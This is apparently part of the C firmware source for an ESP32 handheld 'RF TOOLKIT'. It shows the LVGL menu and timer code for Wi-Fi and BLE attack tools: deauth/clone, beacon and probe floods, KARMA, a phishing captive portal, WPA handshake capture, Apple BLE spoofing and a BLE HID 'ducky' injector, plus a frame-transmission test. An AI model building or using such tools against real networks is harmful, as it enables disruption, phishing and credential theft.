    case TB_BLE_SCAN:  tb_build_ble_scan();    break;
    case TB_BLE_JAM:   tb_build_ble_jam();     break;
    case TB_BLE_MOUSE: tb_build_ble_mouse();   break;
    case TB_BLE_SPOOF: tb_build_ble_spoof();   break;
    case TB_BLE_SKIM:  tb_build_ble_skim();    break;
    case TB_BLE_DUCKY: tb_build_ble_ducky();   break;
    case TB_HELP:      tb_build_help();        break;
    default: break;
    }

    /* 每个工具页底部追加可滚动说明 */
    tb_add_desc(id);

    lv_scr_load_anim(s_tool, LV_SCR_LOAD_ANIM_MOVE_LEFT, 180, 0, false);
}

/* ---------------- menu ---------------- */

static void card_deauth_cb(lv_event_t *e) { LV_UNUSED(e); tb_open_tool(TB_DEAUTH); }
static void card_clients_cb(lv_event_t *e){ LV_UNUSED(e); tb_open_tool(TB_CLIENTS); }
static void card_beacon_cb(lv_event_t *e) { LV_UNUSED(e); tb_open_tool(TB_BEACON); }
static void card_probe_cb(lv_event_t *e)  { LV_UNUSED(e); tb_open_tool(TB_PROBE); }
static void card_mon_cb(lv_event_t *e)    { LV_UNUSED(e); tb_open_tool(TB_MON); }
static void card_hidden_cb(lv_event_t *e) { LV_UNUSED(e); tb_open_tool(TB_HIDDEN); }
static void card_karma_cb(lv_event_t *e)  { LV_UNUSED(e); tb_open_tool(TB_KARMA); }
static void card_portal_cb(lv_event_t *e) { LV_UNUSED(e); tb_open_tool(TB_PORTAL); }
static void card_csa_cb(lv_event_t *e)    { LV_UNUSED(e); tb_open_tool(TB_CSA); }
static void card_cap_cb(lv_event_t *e)    { LV_UNUSED(e); tb_open_tool(TB_CAPTURE); }
static void card_help_cb(lv_event_t *e)   { LV_UNUSED(e); tb_open_tool(TB_HELP); }
static void card_ble_scan_cb(lv_event_t *e){ LV_UNUSED(e); tb_open_tool(TB_BLE_SCAN); }
/* BLE JAM 已从菜单下架（换成 BLE MOUSE），入口回调一并删掉。
 * 页面本身和 div_ble_jam_* 的实现保留，需要时可以再挂回来。 */
static void card_ble_mouse_cb(lv_event_t *e){ LV_UNUSED(e); tb_open_tool(TB_BLE_MOUSE); }
static void card_ble_spoof_cb(lv_event_t *e){ LV_UNUSED(e); tb_open_tool(TB_BLE_SPOOF); }
static void card_ble_skim_cb(lv_event_t *e) { LV_UNUSED(e); tb_open_tool(TB_BLE_SKIM); }
static void card_ble_ducky_cb(lv_event_t *e){ LV_UNUSED(e); tb_open_tool(TB_BLE_DUCKY); }
static void card_back_cb(lv_event_t *e)   { tb_back_cb(e); }

/* Menu rows are created a few per LVGL tick: building all 18 rows in one go
 * starves the idle task long enough to trip the 5 s task watchdog. */
typedef struct {
    const char *sym;
    const char *name;
    const char *hint;
    uint32_t color;
    lv_event_cb_t cb;
} tb_menu_item_t;

/* ───────── 菜单：被动 / 主动 两大模块 ─────────
 *
 * 配色规则照参考图：
 *   被动 = 低饱和的冷色（灰蓝 / 墨绿 / 靛 / 紫）—— 只收不发，视觉上"安静"
 *   主动 = 高饱和的暖色（红 / 橙 / 琥珀）—— 会发射帧，视觉上"刺眼"
 *   BLE 的主动功能用黄 / 柠 / 青，和 Wi-Fi 的暖色分开
 *
 * 行是**整块实色**、白字带阴影，所以颜色直接当背景用（不是文字色）。 */
static const tb_menu_item_t s_passive_items[] = {
    {LV_SYMBOL_LIST,      "MONITOR",   "frames",  0x5C6675, card_mon_cb},
    {LV_SYMBOL_EYE_OPEN,  "CLIENTS",   "devices", 0x3E6B5C, card_clients_cb},
    {LV_SYMBOL_BLUETOOTH, "BLE SCAN",  "devices", 0x4A7360, card_ble_scan_cb},
    {LV_SYMBOL_WARNING,   "SKIMMER",   "hidden",  0x33415A, card_ble_skim_cb},
    {LV_SYMBOL_DOWNLOAD,  "WPA CAP",   "22000",   0x444068, card_cap_cb},
    {LV_SYMBOL_LIST,      "HELP",      "guide",   0x453B60, card_help_cb},
};

static const tb_menu_item_t s_active_items[] = {
    {LV_SYMBOL_CLOSE,     "CLONE",     "bssid",   0xE03B3B, card_deauth_cb},
    {LV_SYMBOL_PLAY,      "CSA",       "switch",  0xE87B2C, card_csa_cb},
    {LV_SYMBOL_PLUS,      "BEACON",    "flood",   0xE0A81E, card_beacon_cb},
    {LV_SYMBOL_UPLOAD,    "PROBE",     "flood",   0xE8782A, card_probe_cb},
    {LV_SYMBOL_EYE_CLOSE, "HIDDEN",    "reveal",  0xD9553A, card_hidden_cb},
    {LV_SYMBOL_REFRESH,   "KARMA",     "mana",    0x14B5A5, card_karma_cb},
    {LV_SYMBOL_ENVELOPE,  "PORTAL",    "phish",   0x1F7BE0, card_portal_cb},
    {LV_SYMBOL_BLUETOOTH, "BLE MOUSE", "touchpad", 0x7E57C2, card_ble_mouse_cb},
    {LV_SYMBOL_PLUS,      "BLE SPOOF", "apple",   0x9BC43A, card_ble_spoof_cb},
    {LV_SYMBOL_KEYBOARD,  "BLE DUCKY", "HID",     0x2AA79B, card_ble_ducky_cb},
    {LV_SYMBOL_LEFT,      "BACK",      "mode",    0x1F8A80, card_back_cb},
};

#define PASSIVE_N ((int)(sizeof(s_passive_items) / sizeof(s_passive_items[0])))
#define ACTIVE_N  ((int)(sizeof(s_active_items)  / sizeof(s_active_items[0])))
#define MENU_PER_PAGE 6
#define MENU_ROW_H    30
#define MENU_ROW_HGT  27

static lv_obj_t *s_menu_list;
static lv_obj_t *s_menu_page_lab;
static lv_obj_t *s_tab_passive;
static lv_obj_t *s_tab_active;
static lv_obj_t *s_tab_passive_lab;
static lv_obj_t *s_tab_active_lab;
static int s_menu_page;
static int s_cat;              /* 0 = 被动, 1 = 主动 */

static void tb_menu_page_build(int page);

static const tb_menu_item_t *tb_cat_items(int cat, int *n)
{
    if (cat == 0) { *n = PASSIVE_N; return s_passive_items; }
    *n = ACTIVE_N; return s_active_items;
}

/* 标签页高亮：选中 = 深色染底 + 2px 亮边 + 亮字
 *            未选中 = 近黑底 + 1px 灰边 + 灰字（照着参考图，未选中的是暗的） */
static void tb_tabs_refresh(void)
{
    bool p_on = (s_cat == 0);

    if (s_tab_passive) {
        lv_obj_set_style_bg_color(s_tab_passive, lv_color_hex(p_on ? 0x0A2E33 : 0x0E0E0E), 0);
        lv_obj_set_style_border_width(s_tab_passive, p_on ? 2 : 1, 0);
        lv_obj_set_style_border_color(s_tab_passive,
                                      lv_color_hex(p_on ? COL_PASSIVE : 0x3A3A3A), 0);
    }
    if (s_tab_passive_lab) {
        lv_obj_set_style_text_color(s_tab_passive_lab,
                                    lv_color_hex(p_on ? COL_PASSIVE : 0x6A6A6A), 0);
    }

    if (s_tab_active) {
        lv_obj_set_style_bg_color(s_tab_active, lv_color_hex(!p_on ? 0x2E0E0E : 0x0E0E0E), 0);
        lv_obj_set_style_border_width(s_tab_active, !p_on ? 2 : 1, 0);
        lv_obj_set_style_border_color(s_tab_active,
                                      lv_color_hex(!p_on ? 0xFF4D4D : 0x3A3A3A), 0);
    }
    if (s_tab_active_lab) {
        lv_obj_set_style_text_color(s_tab_active_lab,
                                    lv_color_hex(!p_on ? 0xFF4D4D : 0x6A6A6A), 0);
    }
}

static void tb_tab_passive_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (s_cat == 0) return;
    s_cat = 0;
    s_menu_page = 0;
    tb_menu_page_build(0);
}

static void tb_tab_active_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (s_cat == 1) return;
    s_cat = 1;
    s_menu_page = 0;
    tb_menu_page_build(0);
}

static void tb_menu_page_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    s_menu_page++;
    tb_menu_page_build(s_menu_page);
}

/* One clickable label per entry: keeps the object count low. */
static void tb_menu_page_build(int page)
{
    if (s_menu_list == NULL) return;

    int n = 0;
    const tb_menu_item_t *items = tb_cat_items(s_cat, &n);
    int pages = (n + MENU_PER_PAGE - 1) / MENU_PER_PAGE;
    if (pages < 1) pages = 1;
    if (page >= pages) page = 0;
    s_menu_page = page;

    lv_obj_clean(s_menu_list);
    tb_tabs_refresh();

    if (s_menu_page_lab) {
        char hdr[32];
        snprintf(hdr, sizeof(hdr), "%s  %d/%d",
                 s_cat ? "ACTIVE" : "PASSIVE", page + 1, pages);
        lv_label_set_text(s_menu_page_lab, hdr);
    }

    int first = page * MENU_PER_PAGE;
    for (int i = 0; i < MENU_PER_PAGE && first + i < n; i++) {
        const tb_menu_item_t *it = &items[first + i];
        char text[48];
        if (it->hint) snprintf(text, sizeof(text), "%s  %s", it->name, it->hint);
        else          snprintf(text, sizeof(text), "%s", it->name);

        /* 整块实色横条：颜色当**背景**，白字压在中间。
         * 原来是把颜色当文字色、背景用深灰卡片，和参考图正好相反。
         *
         * 白字落在黄 / 柠这类亮色上对比度不够，所以底下叠一层淡黑阴影。
         * LVGL 8 没有文字阴影属性，只能画两个 label 错开 1px 模拟。 */
        lv_obj_t *row = tb_box(s_menu_list, 8, 2 + MENU_ROW_H * i,
                               SCR_W - 16, MENU_ROW_HGT, 10,
                               it->color, LV_OPA_COVER, it->color, 0);
        lv_obj_add_flag(row, LV_OBJ_FLAG_CLICKABLE);
        lv_obj_set_ext_click_area(row, 4);
        /* 实色块按下时要看得见反馈：压暗一档而不是换色，保持色彩体系 */
        lv_obj_set_style_bg_color(row, lv_color_darken(lv_color_hex(it->color), LV_OPA_30),
                                  LV_STATE_PRESSED);
        if (it->cb) {
            lv_obj_add_event_cb(row, it->cb, LV_EVENT_CLICKED, NULL);
        }

        lv_obj_t *sh = tb_label(row, text, 0x000000, f_mid);
        lv_obj_set_style_text_opa(sh, 110, 0);
        lv_obj_set_pos(sh, 13, 5);

        lv_obj_t *tx = tb_label(row, text, 0xFFFFFF, f_mid);
        lv_obj_set_pos(tx, 12, 4);
    }

    if (pages > 1) {
        lv_obj_t *pager = tb_box(s_menu_list, 8, 2 + MENU_ROW_H * MENU_PER_PAGE + 4,
                                 SCR_W - 16, 30, 15, 0x1A0A14, LV_OPA_COVER, COL_PINK, 2);
        lv_obj_add_flag(pager, LV_OBJ_FLAG_CLICKABLE);
        lv_obj_set_ext_click_area(pager, 6);
        lv_obj_add_event_cb(pager, tb_menu_page_cb, LV_EVENT_CLICKED, NULL);

        lv_obj_t *more = tb_label(pager,
                                  (page + 1 < pages) ? LV_SYMBOL_DOWN "  NEXT"
                                                     : LV_SYMBOL_UP   "  FIRST",
                                  COL_PINK, f_mid);
        lv_obj_center(more);
    }
}

static void tb_build_menu(void)
{
    s_menu = tb_screen(COL_BG);
    s_menu_page_lab = tb_header(s_menu, "RF TOOLKIT", tb_back_cb);

    /* 两个模块的标签页 */
    s_tab_passive = tb_box(s_menu, 8, 34, 108, 30, 15, 0x0E0E0E,
                           LV_OPA_COVER, 0x3A3A3A, 1);
    lv_obj_add_flag(s_tab_passive, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_add_event_cb(s_tab_passive, tb_tab_passive_cb, LV_EVENT_CLICKED, NULL);
    s_tab_passive_lab = tb_label(s_tab_passive, "PASSIVE", 0x6A6A6A, f_mid);
    lv_obj_center(s_tab_passive_lab);

    s_tab_active = tb_box(s_menu, 124, 34, 108, 30, 15, 0x0E0E0E,
                          LV_OPA_COVER, 0x3A3A3A, 1);
    lv_obj_add_flag(s_tab_active, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_add_event_cb(s_tab_active, tb_tab_active_cb, LV_EVENT_CLICKED, NULL);
    s_tab_active_lab = tb_label(s_tab_active, "ACTIVE", 0x6A6A6A, f_mid);
    lv_obj_center(s_tab_active_lab);

    s_menu_list = tb_box(s_menu, 0, 68, SCR_W, UI_USABLE_H - 68, 0,
                         COL_BG, LV_OPA_COVER, COL_BG, 0);
    lv_obj_clear_flag(s_menu_list, LV_OBJ_FLAG_SCROLLABLE);

    s_cat = 0;
    s_menu_page = 0;
    tb_menu_page_build(0);
}

/* ---------------- refresh timer ---------------- */


#if TOOLBOX_AUTOTEST
/* 三个阶段：打开 BLE 扫描页 -> 打开 DEAUTH 页（切回 Wi-Fi）-> 回菜单 */
static void tb_autotest_cb(lv_timer_t *t)
{
    static int step;
    step++;
    ESP_LOGW(TAG, "AUTOTEST step %d (internal free=%u B)", step,
             (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL));
    if (step == 1) {
        tb_open_tool(TB_BLE_SCAN);
    } else if (step == 2) {
        tb_open_tool(TB_DEAUTH);
    } else {
        tb_tool_back_cb(NULL);
        ESP_LOGW(TAG, "AUTOTEST done (internal free=%u B)",
                 (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL));
    }
}
#endif

#if TOOLBOX_AUTOTEST == 2
/* 帧类型可用性测试：ESP-IDF 5.5 的 esp_wifi_80211_tx() 只放行
 * beacon / probe req / probe resp / action / non-QoS data，
 * deauth(0x0c0) 会被驱动拒绝（wifi:unsupport frame type: 0c0）。
 * 这里实测 beacon 与 probe 是否真的能发出去。 */
static void tb_frametest_cb(lv_timer_t *t)
{
    LV_UNUSED(t);
    static int step;
    static uint32_t base_ok, base_fail;
    uint32_t ok = 0, fail = 0;
    uint8_t ch = 0;
    step++;

    div_atk_stats(&ok, &fail, &ch);

    switch (step) {
    case 1:
        div_atk_beacon_start(s_presets, PRESET_N, 120);
        ESP_LOGW(TAG, "FRAMETEST: beacon START");
        break;
    case 2: {
        div_atk_stats(&ok, &fail, &ch);
        ESP_LOGW(TAG, "FRAMETEST: beacon RESULT ok=%u fail=%u ch=%u",
                 (unsigned)ok, (unsigned)fail, (unsigned)ch);
        base_ok = ok; base_fail = fail;
        div_atk_stop_all();
        break;
    }
    case 3:
        div_atk_probe_start(s_presets, PRESET_N, 120);
        ESP_LOGW(TAG, "FRAMETEST: probe START");
        break;
    case 4:
        div_atk_stats(&ok, &fail, &ch);
        ESP_LOGW(TAG, "FRAMETEST: probe RESULT ok=%u fail=%u ch=%u (prev beacon %u/%u)",
                 (unsigned)ok, (unsigned)fail, (unsigned)ch,
                 (unsigned)base_ok, (unsigned)base_fail);
        div_atk_stop_all();
        ESP_LOGW(TAG, "FRAMETEST: DONE");
        break;
    default:
        break;
    }
}
#endif

static void tb_timer_cb(lv_timer_t *t)
{
    LV_UNUSED(t);

    if (s_snap_p == NULL) return;   /* allocation failed: nothing to show */
    rf_monitor_get_snapshot(s_snap_p);

    switch (s_cur) {
    case TB_DEAUTH:
        if (s_atk_status) tb_refresh_deauth();
        break;
    case TB_CLIENTS:
        if (s_atk_status) tb_refresh_clients();
        break;
    case TB_BEACON:
    case TB_PROBE:
        if (s_atk_status) tb_refresh_flood();
        break;
    case TB_MON:
        if (s_atk_status) tb_refresh_mon();
        break;
    case TB_HIDDEN:
        if (s_atk_status) tb_refresh_hidden();
        break;
    case TB_KARMA:
        if (s_atk_status) tb_refresh_karma();
        break;
    case TB_PORTAL:
        if (s_atk_status) tb_refresh_portal();
        break;
    case TB_CSA:
        if (s_atk_status) tb_refresh_csa();
        break;
    case TB_CAPTURE:
        if (s_atk_status) tb_refresh_capture();
        break;
    case TB_BLE_SCAN:
        if (s_atk_status) tb_refresh_ble_scan();
        break;
    case TB_BLE_JAM:
        if (s_atk_status) tb_refresh_ble_jam();
        break;
    case TB_BLE_MOUSE:
        if (s_atk_status) tb_refresh_ble_mouse();
        break;
    case TB_BLE_SPOOF:
        if (s_atk_status) tb_refresh_ble_spoof();
        break;
    case TB_BLE_SKIM:
        if (s_atk_status) tb_refresh_ble_skim();
        break;
    case TB_BLE_DUCKY:
        if (s_atk_status) tb_refresh_ble_ducky();
        break;
    default:
        break;
    }
}

/* ---------------- public API ---------------- */

void toolbox_build(lv_obj_t *return_screen)
{
    f_small = &lv_font_montserrat_16;
    f_mid = &lv_font_montserrat_18;
    f_big = &lv_font_montserrat_32;
    f_tiny = &lv_font_montserrat_14;

    s_ret = return_screen;
    s_tool = NULL;
    s_tool_body = NULL;
    s_cur = TB_NONE;

    /* Keep internal DRAM free for Wi-Fi / BLE: toolbox state lives in PSRAM,
     * with internal heap as a fallback if PSRAM is unavailable. */
    s_snap_p = (rf_snapshot_t *)heap_caps_malloc(sizeof(rf_snapshot_t),
                                                 MALLOC_CAP_SPIRAM);
    if (s_snap_p == NULL) {
        s_snap_p = (rf_snapshot_t *)malloc(sizeof(rf_snapshot_t));
    }
    if (s_snap_p != NULL) {
        memset(s_snap_p, 0, sizeof(rf_snapshot_t));
    }


    tb_build_menu();

    /* LVGL 现在用自定义分配器（对象池在 PSRAM），lv_mem_monitor 不再有意义，
     * 直接看两种堆的余量更实在。 */
    ESP_LOGW(TAG, "toolbox built: psram free=%u B, internal free=%u B",
             (unsigned)heap_caps_get_free_size(MALLOC_CAP_SPIRAM),
             (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL));

    lv_timer_create(tb_timer_cb, 1000, NULL);

#if TOOLBOX_AUTOTEST == 1
    /* 无人值守自检：自动走一遍 Wi-Fi -> BLE 页面 -> 回菜单 -> Wi-Fi 的
     * 射频交接，用来验证内存是否够、切换是否崩溃。正式固件设为 0。 */
    lv_timer_t *t = lv_timer_create(tb_autotest_cb, 3000, NULL);
    if (t != NULL) {
        lv_timer_set_repeat_count(t, 3);
    }
#endif

#if TOOLBOX_AUTOTEST == 2
    lv_timer_create(tb_frametest_cb, 3000, NULL);
#endif
}

void toolbox_open(void)
{
    if (s_menu == NULL) return;
    lv_scr_load_anim(s_menu, LV_SCR_LOAD_ANIM_MOVE_LEFT, 180, 0, false);
}

void toolbox_build_once(lv_obj_t *return_screen)
{
    if (s_menu != NULL) return;
    /* 先把存储挂起来（后台任务）：首次会格式化，别让用户点保存时才卡 30 秒 */
    div_store_init_async();
    toolbox_build(return_screen);
}

bool toolbox_gesture_back(void)
{
    lv_obj_t *act = lv_scr_act();
    if (act == NULL) return false;

    if (act == s_tool) {
        tb_tool_back_cb(NULL);
        return true;
    }
    if (act == s_menu) {
        tb_back_cb(NULL);
        return true;
    }
    return false;
}
